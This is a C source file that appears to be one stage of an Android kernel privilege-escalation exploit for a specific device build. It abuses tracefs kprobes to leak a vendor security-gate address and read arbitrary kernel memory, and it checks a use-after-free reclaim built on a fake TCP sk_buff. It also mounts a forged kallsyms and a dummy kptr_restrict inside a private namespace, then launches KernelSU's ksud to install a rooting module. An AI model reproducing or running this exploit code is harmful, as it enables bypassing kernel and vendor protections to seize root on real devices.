/*
 * 99490 (PD2505 6.12.58 gdf8d34) late-load stages on top of the 143204 root:
 * tracefs kprobe reads (PHLE gate leak + arbitrary @addr fetch), vivo gate
 * word zeroing (hooks_defend .data+0x308 and module_notify_list+0x40), cred
 * cap_bset fill for exec, private mount ns with live kallsyms + dummy
 * kptr_restrict, then the manager's ksud late-load.
 */

#include <dirent.h>

#define TRACE_ROOT             "/sys/kernel/tracing"
#define MANAGER_PKG_DEFAULT    "me.yuki.fina"
#define KSYMS_RAW_PATH         "/data/local/tmp/ksyms_raw.txt"
#define KSYMS_LIVE_PATH        "/data/local/tmp/ksyms_live.txt"
#define KPTR_DUMMY_PATH        "/data/local/tmp/kptr_dummy"
#define ARM64_SYS_UNSHARE      97L
#define ARM64_SYS_MOUNT        40L
#define ARM64_SYS_FINIT        273L
#define MS_BIND_               0x1000UL
#define MS_PRIVATE_REC_        (0x4000UL | 0x40000UL)

static char g_mgr_pkg[128];
static char g_ksud_path[512];

static int tf_write(const char *path, const char *text)
{
    int fd = open(path, O_WRONLY);
    size_t len = strlen(text);
    ssize_t n;
    int rc = 0;

    if (fd < 0)
        return -errno;
    n = write(fd, text, len);
    if (n != (ssize_t)len)
        rc = -EIO;
    close(fd);
    return rc;
}

static void tf_trunc(const char *path)
{
    int fd = open(path, O_WRONLY | O_TRUNC);

    if (fd >= 0)
        close(fd);
}

static char *tf_read_all(const char *path, size_t *len_out)
{
    int fd = open(path, O_RDONLY);
    size_t cap = 1U << 20, len = 0;
    char *buf;

    if (fd < 0)
        return NULL;
    buf = malloc(cap);
    if (!buf) {
        close(fd);
        return NULL;
    }
    for (;;) {
        ssize_t n;

        if (len + 1 >= cap)
            break;
        n = read(fd, buf + len, cap - len - 1);
        if (n <= 0)
            break;
        len += (size_t)n;
    }
    close(fd);
    buf[len] = 0;
    if (len_out)
        *len_out = len;
    return buf;
}

static uint64_t trace_hex(const char *line, const char *key)
{
    const char *p = strstr(line, key);

    if (!p)
        return 0;
    return strtoull(p + strlen(key), NULL, 16);
}

/* Find the trace record line that mentions `needle` and has key w0=. */
static char *find_trace_line(char *text, const char *needle)
{
    char *line = text;

    while (line && *line) {
        char *nl = strchr(line, '\n');
        char *end = nl ? nl : line + strlen(line);
        char save = *end;

        *end = 0;
        if (strstr(line, needle) && strstr(line, "w0=")) {
            *end = save;
            return line;
        }
        *end = save;
        if (!nl)
            break;
        line = nl + 1;
    }
    return NULL;
}

/* 99490 GATELEAK: kprobe module_sect_read, read hooks_defend's .data
 * section attribute to trigger, fetch $arg2 (kobj) and the gate word
 * value at kobj - phle_kobj_delta (profile). */
static int gateleak(uint64_t *phle_addr_out, uint64_t *phle_val_out)
{
    const char *kp = TRACE_ROOT "/kprobe_events";
    char filt[64];
    char spec[160];
    uint64_t kobj = 0, phle_val = 0;
    int attempt;

    tf_write(kp, "-:kprobes/g99490\n");
    tf_write(kp, "-:g99490\n");
    snprintf(spec, sizeof(spec),
             "p:g99490 module_sect_read kobj=$arg2:x64 phle=-%u($arg2):x64\n",
             g_prof.phle_kobj_delta);
    if (tf_write(kp, spec) != 0) {
        sb_log("GATE_FAIL probe write errno=%d\n", errno);
        return -1;
    }
    snprintf(filt, sizeof(filt), "common_pid == %d\n", (int)getpid());
    tf_write(TRACE_ROOT "/events/kprobes/g99490/filter", filt);
    tf_write(TRACE_ROOT "/events/kprobes/g99490/enable", "1\n");
    tf_trunc(TRACE_ROOT "/trace");
    tf_write(TRACE_ROOT "/tracing_on", "1\n");
    for (attempt = 0; attempt < 8 && !(kobj && phle_val); attempt++) {
        int fd = open("/sys/module/hooks_defend/sections/.data", O_RDONLY);

        if (fd >= 0) {
            char b[64];
            ssize_t n = read(fd, b, sizeof(b));

            (void)n;
            close(fd);
        } else if (attempt == 0) {
            sb_log("[*] gateleak: .data open errno=%d\n", errno);
        }
        usleep(12000);
        tf_write(TRACE_ROOT "/tracing_on", "0\n");
        {
            char *buf = tf_read_all(TRACE_ROOT "/trace", NULL);

            if (buf) {
                char *line = buf;

                while ((line = strstr(line, "g99490")) != NULL) {
                    char *beg = line;

                    while (beg > buf && beg[-1] != '\n')
                        beg--;
                    if (!kobj)
                        kobj = trace_hex(beg, "kobj=");
                    if (!phle_val)
                        phle_val = trace_hex(beg, "phle=");
                    line = strchr(line, '\n');
                    if (!line)
                        break;
                    line++;
                }
                free(buf);
            }
        }
        if (!(kobj && phle_val))
            tf_write(TRACE_ROOT "/tracing_on", "1\n");
    }
    tf_write(TRACE_ROOT "/tracing_on", "0\n");
    tf_write(TRACE_ROOT "/events/kprobes/g99490/enable", "0\n");
    tf_write(kp, "-:g99490\n");
    if (!kobj) {
        sb_log("GATE_FAIL gateleak no record\n");
        return -1;
    }
    *phle_addr_out = kobj - (uint64_t)g_prof.phle_kobj_delta;
    *phle_val_out = phle_val;
    return 0;
}

/* Arbitrary 64-bit kernel reads via a `capable` kprobe with @addr fetch
 * args (W61258 rd_batch form), triggered by finit_module(-1). */
static int kread_addrs(const uint64_t *addrs, int n, uint64_t *out)
{
    static unsigned int seq;
    char name[32], needle[40], spec[1024], path[256];
    int i, len, got = 0, attempt;

    if (n < 1 || n > 8)
        return -1;
    seq++;
    snprintf(name, sizeof(name), "rd%u", seq);
    snprintf(needle, sizeof(needle), "%s:", name);
    len = snprintf(spec, sizeof(spec), "p:%s capable", name);
    for (i = 0; i < n; i++)
        len += snprintf(spec + len, sizeof(spec) - (size_t)len,
                        " w%d=@0x%llx", i, (unsigned long long)addrs[i]);
    snprintf(spec + len, sizeof(spec) - (size_t)len, "\n");
    snprintf(path, sizeof(path), "-:kprobes/%s\n", name);
    tf_write(TRACE_ROOT "/kprobe_events", path);
    if (tf_write(TRACE_ROOT "/kprobe_events", spec) != 0) {
        sb_log("[*] kread: probe write failed\n");
        return -1;
    }
    snprintf(path, sizeof(path), TRACE_ROOT "/events/kprobes/%s/enable",
             name);
    tf_write(path, "1\n");
    tf_trunc(TRACE_ROOT "/trace");
    tf_write(TRACE_ROOT "/tracing_on", "1\n");
    for (attempt = 0; attempt < 4 && !got; attempt++) {
        char *buf;

        (void)syscall(ARM64_SYS_FINIT, -1L, "", 0L);
        usleep(3000);
        tf_write(TRACE_ROOT "/tracing_on", "0\n");
        buf = tf_read_all(TRACE_ROOT "/trace", NULL);
        if (buf) {
            char *line = find_trace_line(buf, needle);

            if (line) {
                char key[16];
                int ok = 1;

                for (i = 0; i < n; i++) {
                    snprintf(key, sizeof(key), "w%d=", i);
                    if (!strstr(line, key)) {
                        ok = 0;
                        break;
                    }
                    out[i] = trace_hex(line, key);
                }
                got = ok;
            }
            free(buf);
        }
        if (!got)
            tf_write(TRACE_ROOT "/tracing_on", "1\n");
    }
    tf_write(TRACE_ROOT "/tracing_on", "0\n");
    snprintf(path, sizeof(path), TRACE_ROOT "/events/kprobes/%s/enable",
             name);
    tf_write(path, "0\n");
    snprintf(path, sizeof(path), "-:%s\n", name);
    tf_write(TRACE_ROOT "/kprobe_events", path);
    return got ? 0 : -1;
}

/* Fetch a socket's `struct sock *` by probing tcp_getsockopt and issuing
 * one TCP_INFO getsockopt on the descriptor. */
static int kprobe_tcp_sk(int fd, uint64_t *sk_out)
{
    const char *kp = TRACE_ROOT "/kprobe_events";
    char filt[64];
    uint64_t sk = 0;
    int attempt;

    tf_write(kp, "-:kprobes/gsk\n");
    if (tf_write(kp, "p:gsk tcp_getsockopt sk=$arg1:x64\n") != 0) {
        sb_log("[*] verify: sk probe write errno=%d\n", errno);
        return -1;
    }
    snprintf(filt, sizeof(filt), "common_pid == %d\n", (int)getpid());
    tf_write(TRACE_ROOT "/events/kprobes/gsk/filter", filt);
    tf_write(TRACE_ROOT "/events/kprobes/gsk/enable", "1\n");
    for (attempt = 0; attempt < 3 && !sk; attempt++) {
        struct tcp_info info;
        socklen_t len = sizeof(info);
        char *buf;

        tf_trunc(TRACE_ROOT "/trace");
        tf_write(TRACE_ROOT "/tracing_on", "1\n");
        memset(&info, 0, sizeof(info));
        (void)getsockopt(fd, IPPROTO_TCP, TCP_INFO, &info, &len);
        usleep(2000);
        tf_write(TRACE_ROOT "/tracing_on", "0\n");
        buf = tf_read_all(TRACE_ROOT "/trace", NULL);
        if (buf) {
            char *line = strstr(buf, "gsk:");

            while (line) {
                char *beg = line;

                while (beg > buf && beg[-1] != '\n')
                    beg--;
                sk = trace_hex(beg, "sk=");
                if (sk)
                    break;
                line = strstr(line + 4, "gsk:");
            }
            free(buf);
        }
    }
    tf_write(TRACE_ROOT "/events/kprobes/gsk/enable", "0\n");
    tf_write(kp, "-:gsk\n");
    if (!sk)
        return -1;
    *sk_out = sk;
    return 0;
}

/* Pre-purge reclaim check: read the victim's out_of_order_queue rb_node
 * (tcp_sock + tcp_ooo_queue_off) and confirm the stale node carries our
 * fake sk_buff (single-node tree, parent_color=3, sk, destructor,
 * truesize/users). */
static int stageb_verify_reclaim(struct stage_b *st, uint64_t target,
                                 uint32_t delta)
{
    uint64_t sk = 0, root = 0, v[6], addrs[6];

    if (kprobe_tcp_sk(st->race.victim_fd, &sk) != 0 || !sk) {
        sb_log("[*] SB verify: sk probe failed\n");
        return 0;
    }
    addrs[0] = sk + g_prof.tcp_ooo_queue_off;
    if (kread_addrs(addrs, 1, &root) != 0) {
        sb_log("[*] SB verify: root kread failed\n");
        return 0;
    }
    if (!root) {
        sb_log("[*] SB verify: ooo root null\n");
        return 0;
    }
    addrs[0] = root;
    addrs[1] = root + 0x08U; /* rb_node.rb_right */
    addrs[2] = root + 0x10U; /* rb_node.rb_left */
    addrs[3] = root + g_prof.skb_sk_off;
    addrs[4] = root + g_prof.skb_destructor_off;
    addrs[5] = root + g_prof.skb_truesize_off;
    if (kread_addrs(addrs, 6, v) != 0) {
        sb_log("[*] SB verify: field kread failed\n");
        return 0;
    }
    if (v[0] == 3U && v[1] == 0U && v[2] == 0U &&
        v[3] == target - g_prof.sk_omem_alloc_off &&
        v[4] == g_prof.sym_sock_ofree + st->slide &&
        v[5] == ((UINT64_C(1) << 32) | (uint64_t)delta))
        return 1;
    sb_log("[*] SB verify: node not fake root=%#" PRIx64 " f=%#" PRIx64
           " %#" PRIx64 " %#" PRIx64 " %#" PRIx64 " %#" PRIx64 " %#" PRIx64
           "\n", root, v[0], v[1], v[2], v[3], v[4], v[5]);
    return 0;
}

static uint64_t read_status_cap(const char *key)
{
    FILE *f = fopen("/proc/self/status", "r");
    char line[256];
    size_t klen = strlen(key);
    uint64_t v = 0;

    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, key, klen)) {
            (void)sscanf(line + klen, "%llx",
                         (unsigned long long *)&v);
            break;
        }
    }
    fclose(f);
    return v;
}

static int build_live_kallsyms(uint64_t slide)
{
    FILE *in = fopen(KSYMS_RAW_PATH, "r");
    FILE *out;
    char line[512];
    unsigned long long added = 0;

    if (!in) {
        sb_log("VIEW_FAIL ksyms raw open errno=%d\n", errno);
        return -1;
    }
    out = fopen(KSYMS_LIVE_PATH, "w");
    if (!out) {
        fclose(in);
        sb_log("VIEW_FAIL ksyms live open errno=%d\n", errno);
        return -1;
    }
    while (fgets(line, sizeof(line), in)) {
        char *p = line, *end, *name;
        unsigned long long a;
        size_t n;

        while (*p == ' ' || *p == '\t')
            p++;
        a = strtoull(p, &end, 16);
        if (end == p)
            continue;
        name = end;
        while (*name == ' ' || *name == '\t')
            name++;
        n = strlen(name);
        while (n && (name[n - 1] == '\n' || name[n - 1] == '\r' ||
                     name[n - 1] == ' '))
            name[--n] = 0;
        if (!*name)
            continue;
        fprintf(out, "%016llx T %s\n", a + (unsigned long long)slide, name);
        added++;
    }
    fflush(out);
    fsync(fileno(out));
    fclose(out);
    fclose(in);
    chmod(KSYMS_LIVE_PATH, 0644);
    sb_log("[*] ksyms live written n=%llu\n", added);
    return added > 100000ULL ? 0 : -1;
}

static int setup_view_ns(void)
{
    long rc;
    int fd;

    rc = syscall(ARM64_SYS_UNSHARE, 0x20000L); /* CLONE_NEWNS */
    sb_log("[*] unshare rc=%ld errno=%d\n", rc, errno);
    if (rc != 0)
        return -1;
    rc = syscall(ARM64_SYS_MOUNT, 0L, (long)"/", 0L, (long)MS_PRIVATE_REC_,
                 0L);
    sb_log("[*] mount private rc=%ld errno=%d\n", rc, errno);
    if (rc != 0)
        return -1;
    rc = syscall(ARM64_SYS_MOUNT, (long)KSYMS_LIVE_PATH, (long)"/proc/kallsyms",
                 0L, (long)MS_BIND_, 0L);
    sb_log("[*] bind kallsyms rc=%ld errno=%d\n", rc, errno);
    if (rc != 0)
        return -1;
    rc = syscall(ARM64_SYS_MOUNT, (long)KPTR_DUMMY_PATH,
                 (long)"/proc/sys/kernel/kptr_restrict", 0L, (long)MS_BIND_,
                 0L);
    sb_log("[*] bind kptr dummy rc=%ld errno=%d\n", rc, errno);
    if (rc != 0)
        return -1;
    fd = open("/proc/kallsyms", O_RDONLY);
    if (fd >= 0) {
        char b[128];
        ssize_t n = read(fd, b, sizeof(b) - 1);

        close(fd);
        if (n > 0) {
            char *nl;

            b[n] = 0;
            nl = strchr(b, '\n');
            if (nl)
                *nl = 0;
            sb_log("[*] kallsyms probe: %s\n", b);
        }
    } else {
        sb_log("VIEW_FAIL kallsyms open errno=%d\n", errno);
        return -1;
    }
    fd = open("/proc/sys/kernel/kptr_restrict", O_RDONLY);
    if (fd >= 0) {
        char b[32];
        ssize_t n = read(fd, b, sizeof(b) - 1);

        close(fd);
        if (n > 0) {
            char *nl;

            b[n] = 0;
            nl = strchr(b, '\n');
            if (nl)
                *nl = 0;
            sb_log("[*] kptr_restrict now=[%s]\n", b);
        }
    }
    return 0;
}

/* Resolve the manager package's ksud lib while we are still shell. */
static int resolve_manager(void)
{
    const char *env = getenv("UAR_MANAGER");
    FILE *pp;
    char cmd[256], line[512], apk[448], dir[512];
    struct stat st;

    snprintf(g_mgr_pkg, sizeof(g_mgr_pkg), "%s",
             env && *env ? env : MANAGER_PKG_DEFAULT);
    snprintf(cmd, sizeof(cmd), "pm path %s 2>/dev/null | head -1",
             g_mgr_pkg);
    pp = popen(cmd, "r");
    if (!pp)
        return -1;
    if (!fgets(line, sizeof(line), pp)) {
        pclose(pp);
        return -1;
    }
    pclose(pp);
    {
        char *p = line;
        size_t n;

        while (*p == ' ' || *p == '\t')
            p++;
        if (!strncmp(p, "package:", 8))
            p += 8;
        n = strlen(p);
        while (n && (p[n - 1] == '\n' || p[n - 1] == '\r' ||
                     p[n - 1] == ' '))
            p[--n] = 0;
        snprintf(apk, sizeof(apk), "%s", p);
    }
    if (!apk[0])
        return -1;
    {
        char *slash = strrchr(apk, '/');

        if (!slash)
            return -1;
        *slash = 0;
        snprintf(dir, sizeof(dir), "%s/lib/arm64", apk);
    }
    snprintf(g_ksud_path, sizeof(g_ksud_path), "%s/libksud.so", dir);
    if (stat(g_ksud_path, &st) == 0 && st.st_size > (1 << 20)) {
        sb_log("[*] manager pkg=%s ksud=%s\n", g_mgr_pkg, g_ksud_path);
        return 0;
    }
    {
        DIR *d = opendir(dir);
        struct dirent *de;

        if (!d) {
            sb_log("[*] manager lib dir missing errno=%d\n", errno);
            return -1;
        }
        while ((de = readdir(d)) != NULL) {
            char path[600];
            size_t nl = strlen(de->d_name);
            FILE *f;
            long sz;
            char *buf;
            int found = 0;

            if (nl < 4 || strcmp(de->d_name + nl - 3, ".so"))
                continue;
            snprintf(path, sizeof(path), "%s/%s", dir, de->d_name);
            f = fopen(path, "rb");
            if (!f)
                continue;
            if (fseek(f, 0, SEEK_END) != 0) {
                fclose(f);
                continue;
            }
            sz = ftell(f);
            if (sz < (1 << 20)) {
                fclose(f);
                continue;
            }
            rewind(f);
            buf = malloc((size_t)sz);
            if (buf && fread(buf, 1, (size_t)sz, f) == (size_t)sz)
                found = memmem(buf, (size_t)sz, "uapi", 4) != NULL;
            free(buf);
            fclose(f);
            if (found) {
                snprintf(g_ksud_path, sizeof(g_ksud_path), "%s", path);
                sb_log("[*] manager pkg=%s ksud=%s\n", g_mgr_pkg,
                       g_ksud_path);
                closedir(d);
                return 0;
            }
        }
        closedir(d);
    }
    return -1;
}

static int module_live(void)
{
    FILE *f = fopen("/proc/modules", "r");
    char line[512];
    int live = 0;

    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "kernelsu ", 9) && strstr(line, " Live"))
            live = 1;
    }
    fclose(f);
    return live;
}

static void dump_cmd(const char *tag, const char *cmd)
{
    FILE *pp = popen(cmd, "r");
    char line[1024];

    if (!pp) {
        sb_log("%s(popen failed: %s)\n", tag, cmd);
        return;
    }
    while (fgets(line, sizeof(line), pp)) {
        size_t n = strlen(line);

        while (n && (line[n - 1] == '\n' || line[n - 1] == '\r'))
            line[--n] = 0;
        sb_log("%s%s\n", tag, line);
    }
    pclose(pp);
}

static int ksu_late_load(void)
{
    int variant;

    {
        const char *post = getenv("UAR_POST_SH");

        if (post && post[0]) {
            pid_t p = fork();
            int st = 0;

            if (p == 0) {
                execl("/system/bin/sh", "sh", post, (char *)NULL);
                _exit(127);
            }
            sb_log("[*] post script %s pid=%d\n", post, (int)p);
            if (p > 0)
                waitpid(p, &st, 0);
            sb_log("[*] post script done status=%d live=%d\n",
                   WIFEXITED(st) ? WEXITSTATUS(st) : -1, module_live());
            return module_live();
        }
    }

    for (variant = 0; variant < 2; variant++) {
        pid_t pid = fork();
        int st = 0, done = 0, t;
        struct timespec t0, t1;
        long ms;

        clock_gettime(CLOCK_MONOTONIC, &t0);
        if (pid == 0) {
            if (variant == 0)
                execl(g_ksud_path, g_ksud_path, "late-load", "--allow-shell",
                      "--package-name", g_mgr_pkg, (char *)NULL);
            else
                execl(g_ksud_path, g_ksud_path, "late-load", (char *)NULL);
            _exit(127);
        }
        if (pid < 0) {
            sb_log("[*] ksud fork failed errno=%d\n", errno);
            return 0;
        }
        sb_log("[*] ksud late-load v%d start pid=%d\n", variant, (int)pid);
        for (t = 0; t < 200; t++) {
            pid_t w = waitpid(pid, &st, WNOHANG);

            if (w == pid) {
                done = 1;
                break;
            }
            if (w < 0)
                break;
            if (module_live())
                break;
            usleep(100000);
        }
        clock_gettime(CLOCK_MONOTONIC, &t1);
        ms = (t1.tv_sec - t0.tv_sec) * 1000L +
             (t1.tv_nsec - t0.tv_nsec) / 1000000L;
        sb_log("[*] ksud late-load v%d done=%d rc=%d sig=%d live=%d ms=%ld\n",
               variant, done,
               done && WIFEXITED(st) ? WEXITSTATUS(st) : -1,
               done && WIFSIGNALED(st) ? WTERMSIG(st) : 0, module_live(),
               ms);
        for (t = 0; t < 30; t++) {
            if (module_live())
                return 1;
            usleep(100000);
        }
        dump_cmd("  lc| ", "logcat -d -t 150 2>/dev/null | grep -iE "
                 "'kernelsu|ksud|late' | tail -25");
        dump_cmd("  dm| ", "dmesg 2>/dev/null | tail -20");
        if (!done) {
            sb_log("[*] ksud late-load v%d still running\n", variant);
            break;
        }
    }
    return module_live();
}
